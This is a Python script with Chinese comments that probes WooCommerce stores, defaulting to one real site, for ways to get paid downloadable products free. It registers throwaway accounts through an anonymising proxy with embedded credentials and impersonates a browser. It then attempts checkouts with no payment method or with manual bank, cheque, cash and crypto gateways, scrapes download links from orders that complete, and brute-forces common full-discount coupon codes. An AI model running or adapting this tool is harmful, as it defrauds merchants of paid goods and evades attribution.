#!/usr/bin/env python3
"""
paid_test.py —— 测付费产品能否通过手动支付网关拿到下载权限

思路：WooCommerce 的 「bacs / cheque / 手动加密」 网关会把订单置为 on-hold，
      但部分店配置成「自动完成」或「无需付款」，那样就能白拿。
另测：
  A. 付费产品 + 无 payment_method 结账
  B. 付费产品 + bacs / cheque / 手动网关
  C. 优惠券（试常见 100% 折扣码）
  D. 购物车价格篡改（Store API 是否接受 price 参数）
"""
import json
import random
import re
import string
import sys
import time

import curl_cffi

PROXY = ("socks5h://06H2R56MEIQUBCGTIHKTJIET280DBTRU9Q2LQ5IIV7NK21PLUNJJU27EDS"
         ":x@crisp.bringyour.com:7171")


def rand(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def run(base):
    print(f"\n{'=' * 66}\n{base}")
    s = curl_cffi.Session(proxy=PROXY, impersonate="chrome")
    email = f"pt{rand(10)}@mailinator.com"

    # 注册
    s.get(f"{base}/my-account/", timeout=50)
    s.post(f"{base}/my-account/", data={
        "email": email, "password": "Str0ng!x" + rand(6),
        "_wp_http_referer": "/my-account/", "register": "Register"},
        timeout=50, headers={"Referer": f"{base}/my-account/"})

    # 找一个付费产品（价格 > 0 且最低）
    r = s.get(f"{base}/wp-json/wc/store/products?per_page=100"
              f"&orderby=price&order=asc", timeout=50)
    if r.status_code != 200:
        print("  products 不可用"); return
    items = r.json()
    paid = [x for x in items if float(x["prices"]["price"]) > 0]
    if not paid:
        print("  本页没有付费产品"); return
    prod = paid[0]
    price = prod["prices"]["price"]
    vids = [v["id"] for v in (prod.get("variations") or [])] or [prod["id"]]
    print(f"  目标: {prod['name'][:50]}  价格 ${price}  变体{vids[:2]}")

    r = s.get(f"{base}/wp-json/wc/store/cart", timeout=45)
    hdr = {"Content-Type": "application/json",
           "Nonce": r.headers.get("Nonce") or "",
           "Cart-Token": r.headers.get("Cart-Token") or "",
           "Origin": base, "Referer": f"{base}/"}

    r = s.post(f"{base}/wp-json/wc/store/cart/add-item",
               json={"id": vids[0], "quantity": 1}, headers=hdr, timeout=50)
    print(f"  add-item {r.status_code}")
    if r.status_code not in (200, 201):
        print("  ", r.text[:150]); return
    hdr["Nonce"] = r.headers.get("Nonce") or hdr["Nonce"]
    hdr["Cart-Token"] = r.headers.get("Cart-Token") or hdr["Cart-Token"]
    try:
        j = r.json()
        print(f"  cart total = {j.get('totals', {}).get('total_price')}")
        print(f"  payment_methods = {[m.get('id') for m in (j.get('payment_methods') or [])][:8]}")
    except Exception:
        pass

    body = {"billing_address": {"first_name": "T", "last_name": "U",
                                "address_1": "1 St", "city": "C", "state": "",
                                "postcode": "00000", "country": "US",
                                "email": email, "phone": "000"},
            "shipping_address": {"first_name": "T", "last_name": "U",
                                 "address_1": "1 St", "city": "C", "state": "",
                                 "postcode": "00000", "country": "US"}}

    print("\n  ### A/B: 各支付方式结账")
    for pm in ["", "bacs", "cheque", "cod", "digages_direct_payments",
               "corexa_crypto_manual", "binbypay_crypto_manual", "npwc_hosted"]:
        b = dict(body)
        if pm:
            b["payment_method"] = pm
        try:
            r = s.post(f"{base}/wp-json/wc/store/checkout", json=b, headers=hdr, timeout=70)
            txt = r.text[:120].replace("\n", " ")
            print(f"    pm={pm or '(none)':26s} -> {r.status_code} {txt}")
            if r.status_code in (200, 201):
                j = r.json()
                st = j.get("status")
                print(f"       ★ order={j.get('order_id')} status={st}")
                if st in ("completed", "processing"):
                    # 试着抓下载链接
                    pr = (j.get("payment_result") or {}).get("redirect_url") or ""
                    for u in [pr, f"{base}/checkoutpage/order-received/{j['order_id']}/?key={j.get('order_key')}"]:
                        if not u:
                            continue
                        rr = s.get(u, timeout=70)
                        m = re.search(r'href="([^"]*download_file=\d+[^"]*)"', rr.text or "")
                        if m:
                            print(f"       ★★ 下载链接: {m.group(1)[:80]}")
                            break
            time.sleep(1)
        except Exception as e:
            print(f"    pm={pm or '(none)':26s} -> ERR {type(e).__name__}")

    print("\n  ### C: 优惠券")
    for code in ["free", "FREE", "100off", "test", "vip", "download"]:
        r = s.post(f"{base}/wp-json/wc/store/cart/apply-coupon",
                   json={"code": code}, headers=hdr, timeout=45)
        if r.status_code == 200:
            try:
                tot = r.json().get("totals", {}).get("total_price")
                print(f"     '{code}' -> 通过，total={tot}")
            except Exception:
                print(f"     '{code}' -> 200")
        time.sleep(0.6)


if __name__ == "__main__":
    for b in sys.argv[1:] or ["https://roposh.com"]:
        run(b.rstrip("/"))